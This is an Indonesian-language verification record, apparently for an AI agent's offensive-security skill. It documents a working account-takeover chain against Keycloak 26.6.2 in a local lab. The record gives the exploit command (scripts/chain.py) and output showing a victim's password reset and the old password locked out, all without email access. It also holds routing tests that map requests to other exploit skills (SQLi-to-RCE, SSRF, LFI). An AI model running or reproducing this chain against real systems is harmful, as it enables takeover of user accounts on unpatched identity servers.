# Verifikasi — keluaran asli

Lab: `kc-lab`, Keycloak 26.6.2, https 127.0.0.1:8889, realm `lab`, akun `victim`
(`emailVerified=false`, password `OldPass!123`). Dijalankan 2026-12-19 UTC.

Perintah:

```
python3 scripts/chain.py --base https://127.0.0.1:8889 --realm lab \
  --client account-console --user victim@lab.local \
  --new-password 'Pwned!2026#lab' --old-password 'OldPass!123' --insecure
```

Tiga baris bukti (tanpa satu pun tautan email dibuka):

```
[5] re-entry reset (note basi)        200 | selector email: True
[6] POST body KOSONG                  200 | halaman: word. New Password Confirm password Sign out from other devices Submit
    field password: ['password-new', 'password-confirm']
[8] login password BARU               200 (ambil token sukses)
[9] login password LAMA               400 invalid_grant (terkunci)
```

Efek samping handler (diambil sebelum/sesudah, `scripts/user-state.sh`):

```
sebelum : emailVerified: False requiredActions: [] enabled: True
sesudah : emailVerified: True requiredActions: [] enabled: True
```

Ulang dari nol pada realm baru `lab2` (setup skrip, bukan langkah manual) juga lulus:

```
client: 201
[8] login password BARU               200 (ambil token sukses)
[9] login password LAMA               400 invalid_grant (terkunci)
```

## Kontrol negatif

- Realm `lab2` sebelum rantai: `victim` login dengan `OldPass!123` → **200** (ATO belum terjadi).
- Setelah rantai: `OldPass!123` → **400 invalid_grant**; hanya password baru yang diterima.
- Versi tertambal (26.6.6+) diharapkan berhenti di langkah 6 dengan `tidak sampai ke Update
  password` — belum diuji di lane ini, dicatat apa adanya.

## Uji tembak routing

Pemicu (5/5 memilih skill ini): ATO lupa password tanpa email · 26.6.2 sampai update password ·
CVE-2026-18963 lab docker · rantai tryAnotherWay · ATO SSO tanpa mailbox.
Mirip (0/3 memilih skill ini): SQLi parameter email → `hx-poc-sqli-upload-rce`; SSRF metadata →
`hx-ssrf-poc`; LFI /etc/passwd → `hx-poc-lfi-ke-rce`.
